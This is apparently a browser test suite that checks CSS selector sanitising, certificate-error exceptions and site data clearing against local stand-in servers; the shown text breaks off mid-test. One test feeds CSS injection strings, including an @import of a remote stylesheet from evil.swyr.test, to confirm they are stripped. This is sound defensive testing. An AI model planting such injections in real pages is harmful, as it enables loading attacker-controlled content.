// Checks for P1 rows of tests/requirements.json in the areas Security and privacy, Extensions, and Data and
// reliability that a hidden run can prove, against local servers, test extensions and local stand-ins only. Names
// under *.swyr.test and *.swyr.dev point at 127.0.0.1 inside the test app (SWYR_TEST_HOST_RULES); .dev is on
// Chromium's HTTPS-only (HSTS) preload list, which is what makes hsts.swyr.dev an HTTPS-only host. The store's update
// and download addresses go to a local stand-in through the main process fetch dispatcher, as in p0-standins.mjs.
// P1S_ONLY=<row id>[,<row id>] runs only those parts; every part runs even when an earlier one failed, and the run
// fails at the end.
import assert from 'node:assert/strict'
import crypto from 'node:crypto'
import { execFileSync } from 'node:child_process'
import fs from 'node:fs'
import http from 'node:http'
import https from 'node:https'
import os from 'node:os'
import path from 'node:path'
import tls from 'node:tls'
import { createRequire } from 'node:module'
import { launch, repo, sleep, tmpDir } from './harness.mjs'
import { watchdog } from '../qa/watchdog.mjs'
import { styleCss } from '../src/main/styles/match.ts'

const require = createRequire(path.join(repo, 'package.json'))
const AdmZip = require('adm-zip')

watchdog('p1-safety', 9)
const step = (name) => console.log('p1-safety:', name)
const only = (process.env.P1S_ONLY || '').split(',').filter(Boolean)
const failures = []
async function part(name, fn) {
  if (only.length && !only.some((id) => name.startsWith(id + ' '))) return
  step(name)
  try {
    await fn()
    console.log('p1-safety: PASS', name)
  } catch (err) {
    console.log('p1-safety: FAIL', name, '\n  ', String(err?.stack || err).split('\n').slice(0, 6).join('\n   '))
    failures.push(name)
  }
}

// ----- hidden-element selectors are selectors only, whatever made the style (picker, shared code, an old file)
await part('DATA-01 a hidden-element selector can never put an at-rule or a remote load into a page', async () => {
  const css = styleCss({
    id: 's',
    hostPattern: 'a.swyr.test',
    enabled: true,
    colors: {},
    css: '',
    js: '',
    hiddenSelectors: ['@import url(https://evil.swyr.test/a.css);', '.x { } @import "b.css"', 'a[href=x];b', '.y\\3b', 'div[style*="url(https://evil.swyr.test)"]', 'img[srcset*=image(]', '.z'.repeat(300), '.c /* x', 'p */ .q', '.ad', 'div > p.sponsored', '[data-x="1"]']
  })
  assert.ok(!/@import|url\(|@/i.test(css), css)
  assert.equal(css, '.ad { display: none !important; }\ndiv > p.sponsored { display: none !important; }\n[data-x="1"] { display: none !important; }')
})

const work = tmpDir('swyr-p1-safety-')

// ----- certificates: two self-signed ones for the same names (neither is trusted by anything in the test app)
function makeCert(name, names) {
  const key = path.join(work, `${name}.key`)
  const crt = path.join(work, `${name}.crt`)
  execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', key, '-out', crt, '-days', '2', '-subj', `/CN=${names[0]}`, '-addext', `subjectAltName=${names.map((n) => `DNS:${n}`).join(',')}`], { stdio: 'ignore' })
  return { key: fs.readFileSync(key, 'utf8'), cert: fs.readFileSync(crt, 'utf8') }
}
const TLS_NAMES = ['bad.swyr.test', 'other.swyr.test', 'hsts.swyr.dev', 'odd.swyr.test', 'bind.swyr.test', 'probe.swyr.test']
const certA = makeCert('a', TLS_NAMES)
const certB = makeCert('b', TLS_NAMES)
let badCert = certA

// ----- a signed CRX3, as the store serves it (the same builder as p0-standins.mjs)
const newKey = () => crypto.generateKeyPairSync('rsa', { modulusLength: 2048 })
const spki = (k) => k.publicKey.export({ type: 'spki', format: 'der' })
const idOf = (der) => [...crypto.createHash('sha256').update(der).digest('hex').slice(0, 32)].map((c) => String.fromCharCode(97 + parseInt(c, 16))).join('')
const varint = (n) => {
  const out = []
  while (n > 127) {
    out.push((n & 127) | 128)
    n >>>= 7
  }
  out.push(n)
  return Buffer.from(out)
}
const field = (num, bytes) => Buffer.concat([varint((num << 3) | 2), varint(bytes.length), bytes])
function crx3(key, files) {
  const zip = new AdmZip()
  for (const [name, text] of Object.entries(files)) zip.addFile(name, Buffer.from(text))
  const archive = zip.toBuffer()
  const der = spki(key)
  const crxId = crypto.createHash('sha256').update(der).digest().subarray(0, 16)
  const signedData = field(1, crxId)
  const len = Buffer.alloc(4)
  len.writeUInt32LE(signedData.length)
  const signature = crypto.sign('sha256', Buffer.concat([Buffer.from('CRX3 SignedData\x00'), len, signedData, archive]), key.privateKey)
  const header = Buffer.concat([field(2, Buffer.concat([field(1, der), field(2, signature)])), field(10000, signedData)])
  const head = Buffer.alloc(12)
  head.write('Cr24', 0)
  head.writeUInt32LE(3, 4)
  head.writeUInt32LE(header.length, 8)
  return Buffer.concat([head, header, archive])
}
const storeKey = newKey()
const STORE_ID = idOf(spki(storeKey))
const UPDATE_URL = 'https://clients2.google.com/service/update2/crx'
const storeManifest = (version) => ({
  manifest_version: 3,
  name: 'swyr update test',
  version,
  description: `version ${version}`,
  update_url: UPDATE_URL,
  // version 4 asks for more than the versions before it: an API permission, site access and a content script's sites
  ...(version === '4.0.0' ? { permissions: ['tabs'], host_permissions: ['https://*.swyr.test/*'], content_scripts: [{ matches: ['https://mail.swyr.test/*'], js: ['c.js'] }] } : {})
})
/** the version the update stand-in offers (null: none newer) */
let offered = null
const updateHits = []

// ----- test extensions: one with an options page (it keeps a value in its own local storage), one without
const optDir = path.join(work, 'ext-options')
fs.mkdirSync(optDir)
fs.writeFileSync(path.join(optDir, 'manifest.json'), JSON.stringify({ manifest_version: 3, name: 'swyr options test', version: '1.0', options_ui: { page: 'options.html', open_in_tab: false } }))
fs.writeFileSync(path.join(optDir, 'options.html'), '<!doctype html><meta charset="utf-8"><title>Options test</title><h1 id="h">options page</h1><script src="options.js"></script>\n')
fs.writeFileSync(path.join(optDir, 'options.js'), "if (!localStorage.getItem('kept')) localStorage.setItem('kept', 'extension value ' + Date.now())\ndocument.getElementById('h').textContent = 'options ready'\n")
const plainDir = path.join(work, 'ext-plain')
fs.mkdirSync(plainDir)
fs.writeFileSync(path.join(plainDir, 'manifest.json'), JSON.stringify({ manifest_version: 3, name: 'swyr no options test', version: '1.0' }))

// ----- the ad blocker's lists for this run: two tracker hosts
const filters = path.join(work, 'filters.txt')
fs.writeFileSync(filters, '||tracker-one.swyr.test^\n||px.tracker-two.swyr.test^\n')

// ----- servers
const hostOnly = (h) => String(h ?? '').replace(/:\d+$/, '')
/** every request the http server saw: { host, path, headers } */
const seen = []
const tlsSeen = []
const html = (res, body, headers = {}) => {
  res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store', ...headers })
  res.end(body)
}
const GIF = Buffer.from('R0lGODlhAQABAAAAACw=', 'base64')
let HP = 0
const at = (host, p) => `http://${host}:${HP}${p}`
const server = http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x')
  const host = hostOnly(req.headers.host)
  seen.push({ host, path: u.pathname + u.search, headers: req.headers })
  const p = u.pathname
  if (p === '/ping') return res.end('ok')
  if (p === '/update') {
    // the store's update service: a newer version when one is offered
    updateHits.push(Date.now())
    const app = offered
      ? { appid: STORE_ID, status: 'ok', updatecheck: { status: 'ok', manifest: { version: offered, packages: { package: [{ name: `swyr-${offered}.crx` }] } }, urls: { url: [{ codebase: `https://clients2.google.com/crx/${offered}.crx` }] } } }
      : { appid: STORE_ID, status: 'ok', updatecheck: { status: 'noupdate' } }
    res.writeHead(200, { 'content-type': 'application/json' })
    return res.end(`)]}'\n` + JSON.stringify({ response: { protocol: '3.1', app: [app] } }))
  }
  if (p.startsWith('/crx/')) {
    const version = p.slice(5).replace(/\.crx$/, '')
    res.writeHead(200, { 'content-type': 'application/x-chrome-extension' })
    return res.end(crx3(storeKey, { 'manifest.json': JSON.stringify(storeManifest(version)), 'c.js': '// content script\n' }))
  }
  if (p === '/site')
    return html(res, `<!doctype html><title>Site ${host}</title><h1>${host}</h1>`, { 'set-cookie': `server_${host.split('.')[0]}=1; Path=/; Max-Age=86400` })
  if (p === '/big.js') {
    res.writeHead(200, { 'content-type': 'text/javascript', 'cache-control': 'max-age=86400' })
    return res.end('// ' + 'x'.repeat(200000) + '\nwindow.__big = true\n')
  }
  if (p === '/cached') return html(res, `<!doctype html><title>Cached</title><script src="/big.js"></script>`)
  if (p === '/file.txt') {
    res.writeHead(200, { 'content-type': 'application/octet-stream', 'content-disposition': `attachment; filename="${u.searchParams.get('n') || 'file'}.txt"` })
    return res.end('download bytes\n')
  }
  if (p === '/gpc')
    return html(
      res,
      `<!doctype html><title>GPC</title><img src="/pixel?from=img"><iframe src="${at('b.swyr.test', '/frame')}"></iframe>
<script>fetch('/pixel?from=fetch')</script>`
    )
  if (p === '/img-bind') return html(res, `<!doctype html><title>img-bind</title><img src="${tlsAt('bind.swyr.test', '/pic')}">`)
  if (p === '/frame') return html(res, `<!doctype html><title>frame</title><img src="/pixel?from=frame-img">`)
  if (p === '/pixel') {
    res.writeHead(200, { 'content-type': 'image/gif', 'cache-control': 'no-store' })
    return res.end(GIF)
  }
  if (p === '/trackers')
    return html(
      res,
      `<!doctype html><title>Trackers</title><script src="${at('tracker-one.swyr.test', '/t.js')}"></script>
<img src="${at('px.tracker-two.swyr.test', '/p.gif?1')}"><img src="${at('px.tracker-two.swyr.test', '/p.gif?2')}"><img src="/pixel?own">`
    )
  if (p === '/t.js') {
    res.writeHead(200, { 'content-type': 'text/javascript' })
    return res.end('window.__tracked = true')
  }
  if (p === '/p.gif') {
    res.writeHead(200, { 'content-type': 'image/gif' })
    return res.end(GIF)
  }
  html(res, `<!doctype html><title>${p.split('/').pop() || host}</title><h1>${p}</h1>`)
})
await new Promise((r) => server.listen(0, '127.0.0.1', r))
HP = server.address().port

const tlsOptions = {
  key: certA.key,
  cert: certA.cert,
  // no TLS session tickets: a resumed session would skip the certificate, and the test swaps it
  secureOptions: crypto.constants.SSL_OP_NO_TICKET,
  SNICallback: (_name, cb) => cb(null, tls.createSecureContext({ key: badCert.key, cert: badCert.cert, secureOptions: crypto.constants.SSL_OP_NO_TICKET }))
}
const tlsHandler = (req, res) => {
  tlsSeen.push({ host: hostOnly(req.headers.host), path: req.url })
  res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' })
  res.end(`<!doctype html><title>secret ${hostOnly(req.headers.host)}</title><p>the page behind the certificate</p>`)
}
const secure = https.createServer(tlsOptions, tlsHandler)
await new Promise((r) => secure.listen(0, '127.0.0.1', r))
const SP = secure.address().port
// the same site on a second port: an exception is for one host and port
const secure2 = https.createServer(tlsOptions, tlsHandler)
await new Promise((r) => secure2.listen(0, '127.0.0.1', r))
const SP2 = secure2.address().port
const tlsAt = (host, p) => `https://${host}:${SP}${p}`

process.env.SWYR_TEST_HOST_RULES = ['*.swyr.test', '*.swyr.dev'].map((h) => `MAP ${h} 127.0.0.1`).join(',')
process.env.SWYR_ADBLOCK_FILTERS = filters
delete process.env.SWYR_TEST_TRUST_CERT
process.env.SWYR_WARM_TABS ??= '3'

const userData = tmpDir('swyr-p1-safety-profile-')
const downloadsDir = tmpDir('swyr-p1-safety-dl-')
let t = await launch({ userData, log: process.env.SWYR_TEST_LOG === '1' })
await t.waitFor((s) => s.windows?.length, 'window').then(() => t.dispatch('settings.set', { spacesEnabled: true }))
const ev = (fn, arg) => t.app.evaluate(fn, arg)
const win = (s) => s.windows[0]
const active = (s) => s.items.find((i) => i.id === win(s).activeItemId)
const tabEval = (js) => ev((_e, code) => globalThis.__swyr.evalInActiveTab(code), js)
const inContents = (prefix, js) =>
  ev(({ webContents }, [p, c]) => {
    const wc = webContents.getAllWebContents().find((w) => !w.isDestroyed() && w.getURL().startsWith(p))
    return wc ? wc.executeJavaScript(c, true) : null
  }, [prefix, js])
const overlayJs = (js) => inContents('swyr://overlay', js)
async function until(get, ok, label, ms = 10000) {
  const t0 = Date.now()
  let v
  while (Date.now() - t0 < ms) {
    v = await get().catch(() => undefined)
    if (ok(v)) return v
    await sleep(150)
  }
  throw new Error(`timeout: ${label} (last ${JSON.stringify(v)})`)
}
async function open(url, title) {
  const itemId = await t.dispatch('tab.new', { url })
  await t.waitFor((s) => {
    const it = s.items.find((i) => i.id === itemId)
    return it && win(s).activeItemId === itemId && !win(s).tabs[itemId]?.loading && (title ? it.title === title : it.url)
  }, 'loaded ' + url)
  await sleep(200)
  return itemId
}
/** the profile session of the tabs (its partition) */
let partition = ''
const ses = (fn, arg) => ev((electron, [part, a, src]) => new Function('electron', 'ses', 'a', `return (${src})(electron, ses, a)`)(electron, electron.session.fromPartition(part), a), [partition, arg, fn.toString()])
const activeHref = () => tabEval('location.href').catch(() => '')
const errorPageFor = (url) => (href) => typeof href === 'string' && href.startsWith('swyr://error') && new URL(href).searchParams.get('url') === url
const pageText = () => tabEval('document.body.innerText').catch(() => '')
const clickTestId = (id) => tabEval(`(() => { const b = document.querySelector('[data-testid="${id}"]'); if (!b) return false; b.click(); return true })()`)

try {
  let s = await t.waitFor((s) => s.windows?.length === 1, 'started')
  await t.dispatch('settings.set', { downloadDirectory: downloadsDir, httpsFirst: false })
  await open(at('a.swyr.test', '/start'), 'start')
  partition = await ev(() => globalThis.__swyr.activePartition())

  // ===================================================================== SEC-05
  await part('SEC-05 a certificate error page offers Proceed behind Advanced, for that host, certificate and profile, until swyr quits', async () => {
    const secret = tlsAt('bad.swyr.test', '/secret')
    await t.dispatch('tab.new', { url: secret })
    await until(activeHref, errorPageFor(secret), 'the certificate error page')
    let text = await until(pageText, (v) => /isn't private/.test(v ?? ''), 'the error text')
    assert.ok(!/proceed/i.test(text), 'no Proceed before Advanced: ' + text)
    assert.equal(tlsSeen.filter((r) => r.path === '/secret').length, 0, 'nothing was sent to the site')
    assert.equal(await clickTestId('cert-advanced'), true, 'Advanced is on the page')
    text = await until(pageText, (v) => /Proceed to bad\.swyr\.test \(unsafe\)/.test(v ?? ''), 'Proceed behind Advanced')
    assert.match(text, /could not prove that it is bad\.swyr\.test/, 'the warning explains the risk')
    assert.equal(await clickTestId('cert-proceed'), true)
    s = await t.waitFor((s) => active(s)?.title === 'secret bad.swyr.test', 'the page loaded after Proceed')
    assert.equal(tlsSeen.filter((r) => r.path === '/secret').length, 1)
    const info = await t.dispatch('siteSettings.info')
    assert.equal(info.certificateException, true, 'Site Settings says the warning is off for this site')
    // the same host again: no question until swyr quits
    await open(tlsAt('bad.swyr.test', '/again'), 'secret bad.swyr.test')
    // another host with the same certificate: asked again (an exception is per host)
    const other = tlsAt('other.swyr.test', '/x')
    await t.dispatch('tab.new', { url: other })
    await until(activeHref, errorPageFor(other), 'another host still has the error page')
    // a private window has its own exceptions
    const priv = await t.dispatch('window.newIncognito', { url: tlsAt('bad.swyr.test', '/private') })
    await until(
      () => ev(({ webContents, session }, [part]) => webContents.getAllWebContents().filter((w) => !w.isDestroyed() && w.session !== session.fromPartition(part)).map((w) => w.getURL()), [partition]),
      (urls) => Array.isArray(urls) && urls.some((u) => errorPageFor(tlsAt('bad.swyr.test', '/private'))(u)),
      'the private window shows the error page'
    )
    await ev((_e, id) => globalThis.__swyr.dispatchIn(id, 'window.close'), priv)
    await t.waitFor((s) => s.windows.length === 1, 'private window closed')
    // Turn back on (Site Settings): the next load asks again
    await open(tlsAt('bad.swyr.test', '/once-more'), 'secret bad.swyr.test')
    assert.equal(await t.dispatch('cert.revoke', {}), true)
    const asked = tlsAt('bad.swyr.test', '/asked')
    await t.dispatch('tab.new', { url: asked })
    await until(activeHref, errorPageFor(asked), 'warnings back on')
    await clickTestId('cert-advanced')
    await until(pageText, (v) => /Proceed to/.test(v ?? ''), 'Proceed offered again')
    await clickTestId('cert-proceed')
    await t.waitFor((s) => active(s)?.title === 'secret bad.swyr.test', 'proceeded again')
    // a different bad certificate on the same host: asked again (the exception names the certificate)
    badCert = certB
    await ses((_e, s) => s.closeAllConnections())
    const swapped = tlsAt('bad.swyr.test', '/swapped')
    await t.dispatch('tab.new', { url: swapped })
    await until(activeHref, errorPageFor(swapped), 'a new certificate asks again')
    badCert = certA
    // an HTTPS-only host (HSTS preload: all of .dev): no Proceed, and the command refuses
    const strict = tlsAt('hsts.swyr.dev', '/')
    await t.dispatch('tab.new', { url: strict })
    await until(activeHref, errorPageFor(strict), 'the HSTS host error page')
    await clickTestId('cert-advanced')
    text = await until(pageText, (v) => /only accepts secure connections/.test(v ?? ''), 'the HSTS explanation')
    assert.ok(!/Proceed to/.test(text), 'no Proceed on an HTTPS-only host: ' + text)
    assert.equal(await t.dispatch('cert.proceed', { url: strict }), false, 'Proceed refused for an HTTPS-only host')
    // a host that never failed cannot be passed by asking
    assert.equal(await t.dispatch('cert.proceed', { url: tlsAt('never.swyr.test', '/') }), false)
  })

  // ----- SEC-05 hardening: what may be passed, the HTTPS-only check, host and port, the certificate shown, the mark
  const fpA = new crypto.X509Certificate(certA.cert).fingerprint256
  const fpB = new crypto.X509Certificate(certB.cert).fingerprint256
  const pageInvoke = (command, payload) => tabEval(`window.swyr.invoke(${JSON.stringify(command)}, ${JSON.stringify(payload)}).catch((e) => 'threw ' + e.message)`)
  const openErrorPage = async (url) => {
    await t.dispatch('tab.new', { url })
    await until(activeHref, errorPageFor(url), 'the certificate error page for ' + url)
    await until(pageText, (v) => /isn't private|not private|certificate/i.test(v ?? ''), 'the error text')
    assert.equal(await clickTestId('cert-advanced'), true, 'Advanced is on the page')
    return until(pageText, (v) => /Proceed to|You cannot visit/.test(v ?? ''), 'the verdict under Advanced')
  }

  await part('SEC-05 only the listed certificate errors can be passed; any other error never', async () => {
    // Chromium reports ERR_CERTIFICATE_TRANSPARENCY_REQUIRED (-214) for this host: an error outside the list
    await ses((_e, s) => s.setCertificateVerifyProc((req, cb) => cb(req.hostname === 'odd.swyr.test' ? -214 : -3)))
    try {
      const url = tlsAt('odd.swyr.test', '/odd')
      const text = await openErrorPage(url)
      assert.match(text, /ERR_CERTIFICATE_TRANSPARENCY_REQUIRED/, 'the error outside the list')
      assert.ok(!/Proceed to/.test(text), 'no Proceed for an error outside the list: ' + text)
      assert.match(text, /cannot be accepted at all/)
      assert.equal(await pageInvoke('cert.proceed', { url, fingerprint: fpA }), false, 'the error page cannot pass it either')
    } finally {
      await ses((_e, s) => s.setCertificateVerifyProc(null))
    }
  })

  await part('SEC-05 the HTTPS-only check sends nothing in clear text, and a host it cannot ask about gets no Proceed', async () => {
    // a private window: its session may be watched without touching the profile's request extension
    const url = tlsAt('probe.swyr.test', '/p')
    const priv = await t.dispatch('window.newIncognito', { url })
    /** run fn(wc) in main against the private window's error page */
    const onPriv = (fn) =>
      ev((electron, [part, src]) => {
        const wc = electron.webContents.getAllWebContents().find((w) => !w.isDestroyed() && w.session !== electron.session.fromPartition(part) && w.getURL().startsWith('swyr://error'))
        return wc ? new Function('wc', `return (${src})(wc)`)(wc) : null
      }, [partition, fn.toString()])
    await until(() => onPriv(() => true), (v) => v === true, 'the private error page')
    // every request the session sends in clear text to a swyr.test name, and how it ended
    await onPriv((wc) => {
      globalThis.__plain = []
      const filter = { urls: ['http://*.swyr.test/*', 'http://*.swyr.test:*/*'] }
      wc.session.webRequest.onErrorOccurred(filter, (d) => globalThis.__plain.push(d.url + ' ' + d.error))
      wc.session.webRequest.onCompleted(filter, (d) => globalThis.__plain.push(d.url + ' completed'))
      wc.session.webRequest.onBeforeRedirect(filter, (d) => globalThis.__plain.push(d.url + ' redirect'))
    })
    const inPriv = (js) => ev((electron, [part, j]) => {
      const wc = electron.webContents.getAllWebContents().find((w) => !w.isDestroyed() && w.session !== electron.session.fromPartition(part) && w.getURL().startsWith('swyr://error'))
      return wc ? wc.executeJavaScript(j, true) : null
    }, [partition, js])
    await inPriv(`document.querySelector('[data-testid="cert-advanced"]').click()`)
    const text = await until(() => inPriv('document.body.innerText'), (v) => /Proceed to|You cannot visit/.test(v ?? ''), 'the verdict')
    assert.match(text, /Proceed to probe\.swyr\.test \(unsafe\)/, 'a host that is not HTTPS-only may be passed')
    const plain = await ev(() => globalThis.__plain)
    assert.deepEqual(plain.filter((x) => !/ERR_UNSAFE_PORT/.test(x)), [], 'no clear-text request was tried: ' + JSON.stringify(plain))
    await ev((_e, id) => globalThis.__swyr.dispatchIn(id, 'window.close'), priv)
    await t.waitFor((s) => s.windows.length === 1, 'private window closed')
    // a name the check cannot ask about counts as HTTPS-only ("~" is no DNS name character; "_" is, see
    // protocol-gesture-e2e.mjs F7)
    const odd = tlsAt('odd~name.swyr.test', '/x')
    const t2 = await openErrorPage(odd)
    assert.ok(!/Proceed to/.test(t2), 'no Proceed when the check cannot answer: ' + t2)
  })

  await part('SEC-05 the exception holds for that host and port only', async () => {
    badCert = certA
    await ses((_e, s) => s.closeAllConnections())
    await open(tlsAt('bad.swyr.test', '/port-one'), 'secret bad.swyr.test')
    const other = `https://bad.swyr.test:${SP2}/port-two`
    await t.dispatch('tab.new', { url: other })
    await until(activeHref, errorPageFor(other), 'another port of the same host asks again')
  })

  await part('SEC-05 Proceed is for the certificate the error page showed, from that page only', async () => {
    badCert = certA
    await ses((_e, s) => s.closeAllConnections())
    const url = tlsAt('bind.swyr.test', '/bound')
    const text = await openErrorPage(url)
    assert.match(text, /Proceed to bind\.swyr\.test \(unsafe\)/)
    // Advanced names the certificate: subject, issuer and SHA-256 fingerprint
    assert.equal(await tabEval(`document.querySelector('[data-testid="cert-fingerprint"]')?.textContent ?? null`), fpA)
    assert.match(await tabEval(`document.querySelector('[data-testid="cert-subject"]')?.textContent ?? ''`), /bad\.swyr\.test/)
    assert.match(await tabEval(`document.querySelector('[data-testid="cert-issuer"]')?.textContent ?? ''`), /bad\.swyr\.test/)
    const errorTab = (await t.state()).windows[0].activeItemId
    // not from anywhere but the error page
    assert.equal(await t.dispatch('cert.proceed', { url }), false, 'a command from outside the page')
    assert.equal(await t.dispatch('cert.proceed', { url, fingerprint: fpA }), false, 'a command from outside the page, with the right certificate')
    // not for another certificate
    assert.equal(await pageInvoke('cert.proceed', { url, fingerprint: fpB }), false, 'a certificate the page did not show')
    assert.equal(await pageInvoke('cert.proceed', { url: tlsAt('bind.swyr.test', '/elsewhere'), fingerprint: fpA }), false, 'an address the page is not about')
    // a later subresource error for the same host (another certificate) does not change what the page's Proceed accepts
    badCert = certB
    await ses((_e, s) => s.closeAllConnections())
    await open(at('a.swyr.test', '/img-bind'), 'img-bind')
    await sleep(800)
    await t.dispatch('tab.activate', { id: errorTab })
    await t.waitFor((s) => s.windows[0].activeItemId === errorTab, 'back on the error page')
    assert.equal(await clickTestId('cert-proceed'), true)
    // the page loads again: the server now has certificate B, which was never accepted
    await sleep(1500)
    await until(activeHref, errorPageFor(url), 'certificate B still stops the page')
    assert.notEqual(active(await t.state())?.title, 'secret bind.swyr.test')
    badCert = certA
    await ses((_e, s) => s.closeAllConnections())
  })

  await part('SEC-05 while an exception is on, the URL row says Not secure and opens Site Settings, where it can be turned off', async () => {
    badCert = certA
    await ses((_e, s) => s.closeAllConnections())
    const W = (await t.state()).windows[0].id
    const shell = (js) => ev((_e, [w, j]) => globalThis.__swyr.shellEvalIn(w, j), [W, js])
    await open(tlsAt('bad.swyr.test', '/mark'), 'secret bad.swyr.test')
    await until(() => shell(`document.querySelector('[data-testid="url-not-secure"]')?.textContent ?? null`), (v) => v === 'Not secure', 'the Not secure mark')
    await open(at('a.swyr.test', '/plain-page'), 'plain-page')
    await until(() => shell(`Boolean(document.querySelector('[data-testid="url-not-secure"]'))`), (v) => v === false, 'no mark on another site')
    await open(tlsAt('bad.swyr.test', '/mark-again'), 'secret bad.swyr.test')
    await until(() => shell(`Boolean(document.querySelector('[data-testid="url-not-secure"]'))`), (v) => v === true, 'the mark again')
    await shell(`document.querySelector('[data-testid="url-not-secure"]').click()`)
    await t.waitFor((s) => win(s).overlay?.kind === 'siteSettings', 'Site Settings opened from the mark')
    await until(() => overlayJs(`(() => { const b = document.querySelector('[data-testid="site-cert-revoke"]'); if (!b) return false; b.click(); return true })()`), (v) => v === true, 'Turn back on')
    await until(() => shell(`Boolean(document.querySelector('[data-testid="url-not-secure"]'))`), (v) => v === false, 'the mark goes with the exception')
    await t.dispatch('overlay.close')
  })

  // ===================================================================== SEC-12 / STOR-01
  const writeData = (tag) =>
    tabEval(`(async () => {
      document.cookie = 'page_${tag}=1; path=/; max-age=86400'
      localStorage.setItem('ls_${tag}', 'v'.repeat(60000))
      await new Promise((resolve, reject) => {
        const r = indexedDB.open('db_${tag}', 1)
        r.onupgradeneeded = () => r.result.createObjectStore('s')
        r.onerror = () => reject(r.error)
        r.onsuccess = () => {
          const tx = r.result.transaction('s', 'readwrite')
          // random bytes: the database compresses anything with a pattern
          const bytes = new Uint8Array(400000)
          for (let i = 0; i < bytes.length; i += 65536) crypto.getRandomValues(bytes.subarray(i, i + 65536))
          tx.objectStore('s').put(bytes, 'blob')
          tx.oncomplete = () => { r.result.close(); resolve() }
          tx.onerror = () => reject(tx.error)
        }
      })
      return true
    })()`)
  const readData = (tag) =>
    tabEval(`(async () => ({
      cookie: document.cookie,
      ls: localStorage.getItem('ls_${tag}') ? 'set' : null,
      dbs: (await indexedDB.databases()).map((d) => d.name)
    }))()`)

  await part('SEC-12 Site Settings clears one site’s cookies and storage, and another site keeps its own', async () => {
    const A = at('a.swyr.test', '/site')
    const B = at('b.swyr.test', '/site')
    await open(B, 'Site b.swyr.test')
    assert.equal(await writeData('b'), true)
    await open(A, 'Site a.swyr.test')
    assert.equal(await writeData('a'), true)
    let a = await readData('a')
    assert.match(a.cookie, /page_a=1/)
    assert.match(a.cookie, /server_a=1/)
    assert.equal(a.ls, 'set')
    assert.deepEqual(a.dbs, ['db_a'])
    // the Clear button of Site Settings, in the popover
    await t.dispatch('siteSettings.open')
    await t.waitFor((s) => win(s).overlay?.kind === 'siteSettings', 'popover open')
    await until(() => overlayJs(`Boolean([...document.querySelectorAll('[role="dialog"] button')].find((b) => b.textContent.trim() === 'Clear'))`), (v) => v === true, 'the Clear button')
    await overlayJs(`[...document.querySelectorAll('[role="dialog"] button')].find((b) => b.textContent.trim() === 'Clear').click()`)
    await until(() => ses((_e, s, url) => s.cookies.get({ url }).then((l) => l.length), A), (n) => n === 0, 'the site has no cookies')
    await t.dispatch('overlay.close')
    await t.dispatch('tab.navigate', { url: at('a.swyr.test', '/plain') })
    await t.waitFor((s) => active(s)?.url === at('a.swyr.test', '/plain') && !win(s).tabs[win(s).activeItemId]?.loading, 'a page without a cookie')
    a = await readData('a')
    assert.equal(a.cookie, '', 'cookies gone')
    assert.equal(a.ls, null, 'local storage gone')
    assert.deepEqual(a.dbs, [], 'IndexedDB gone')
    await open(B, 'Site b.swyr.test')
    const b = await readData('b')
    assert.match(b.cookie, /page_b=1/, 'the other site keeps its cookies')
    assert.equal(b.ls, 'set')
    assert.deepEqual(b.dbs, ['db_b'])
  })

  await part('STOR-01 Site Settings shows how much a site stores (cookies, local storage, databases) and Chromium’s quota for it', async () => {
    const A = at('a.swyr.test', '/site')
    await open(A, 'Site a.swyr.test')
    await writeData('a')
    const st = await until(() => t.dispatch('siteSettings.storage'), (v) => v && v.usage >= 400000, 'usage counted')
    assert.equal(st.origin, at('a.swyr.test', '').replace(/\/$/, ''))
    assert.ok(st.cookies >= 2, 'cookies counted: ' + JSON.stringify(st))
    assert.ok(st.localStorageBytes >= 120000, 'local storage counted: ' + JSON.stringify(st))
    assert.ok(st.quota > st.usage, 'Chromium’s quota for the site: ' + JSON.stringify(st))
    // the same figures beside the Clear button
    await t.dispatch('siteSettings.open')
    await t.waitFor((s) => win(s).overlay?.kind === 'siteSettings', 'popover open')
    const shown = await until(() => overlayJs(`document.querySelector('[data-testid="site-storage"]')?.textContent ?? null`), (v) => typeof v === 'string' && /cookies/.test(v), 'the storage line')
    assert.match(shown, /^Uses (\d+(\.\d)?) (KB|MB) · \d+ cookies · limit \d+(\.\d)? (MB|GB|TB)$/, shown)
    await overlayJs(`[...document.querySelectorAll('[role="dialog"] button')].find((b) => b.textContent.trim() === 'Clear').click()`)
    const after = await until(() => t.dispatch('siteSettings.storage'), (v) => v && v.cookies === 0 && v.usage < 100000 && v.localStorageBytes === 0, 'figures after Clear', 15000)
    assert.ok(after.quota > 0)
    await t.dispatch('overlay.close')
  })

  // ===================================================================== SEC-13
  await part('SEC-13 Clear Browsing Data clears history, cookies and site data, cache and downloads for a time range, or all time', async () => {
    const OLD = at('old.swyr.test', '/site')
    const NEW = at('new.swyr.test', '/site')
    const dl = async (name) => {
      await t.dispatch('tab.new', { url: at('old.swyr.test', `/file.txt?n=${name}`) })
      await t.waitFor((s) => (s.downloads || []).some((d) => d.filename === `${name}.txt` && d.state === 'completed'), 'downloaded ' + name)
    }
    await open(OLD, 'Site old.swyr.test')
    await writeData('old')
    await dl('before')
    await open(at('old.swyr.test', '/cached'), 'Cached')
    await sleep(1200)
    const t0 = Date.now()
    await sleep(300)
    await open(NEW, 'Site new.swyr.test')
    await writeData('new')
    await dl('after')
    const cacheBefore = await ses((_e, s) => s.getCacheSize())
    assert.ok(cacheBefore > 100000, 'something is cached: ' + cacheBefore)
    const visited = async () => (await t.dispatch('history.query', { query: '', limit: 500 })).map((v) => v.url)
    assert.ok((await visited()).includes(NEW))
    // the range: since t0 (what the sheet's "Last hour" does with an hour)
    const r = await t.dispatch('browsingData.clear', { from: t0 })
    assert.ok(r && r.sites >= 1, JSON.stringify(r))
    let urls = await visited()
    assert.ok(!urls.includes(NEW), 'the visit in the range is gone')
    assert.ok(urls.includes(OLD), 'the visit before it stays')
    s = await t.state()
    assert.deepEqual((s.downloads || []).map((d) => d.filename).sort(), ['before.txt'], 'the download in the range left the list')
    const cookiesOf = (host) => ses((_e, s, url) => s.cookies.get({ url }).then((l) => l.map((c) => c.name).sort()), at(host, '/'))
    assert.deepEqual(await cookiesOf('new.swyr.test'), [], 'cookies of the site in the range are gone')
    assert.deepEqual(await cookiesOf('old.swyr.test'), ['page_old', 'server_old'], 'the older site keeps its cookies')
    assert.ok((await ses((_e, s) => s.getCacheSize())) < cacheBefore / 10, 'the cache was emptied')
    await open(NEW, 'Site new.swyr.test')
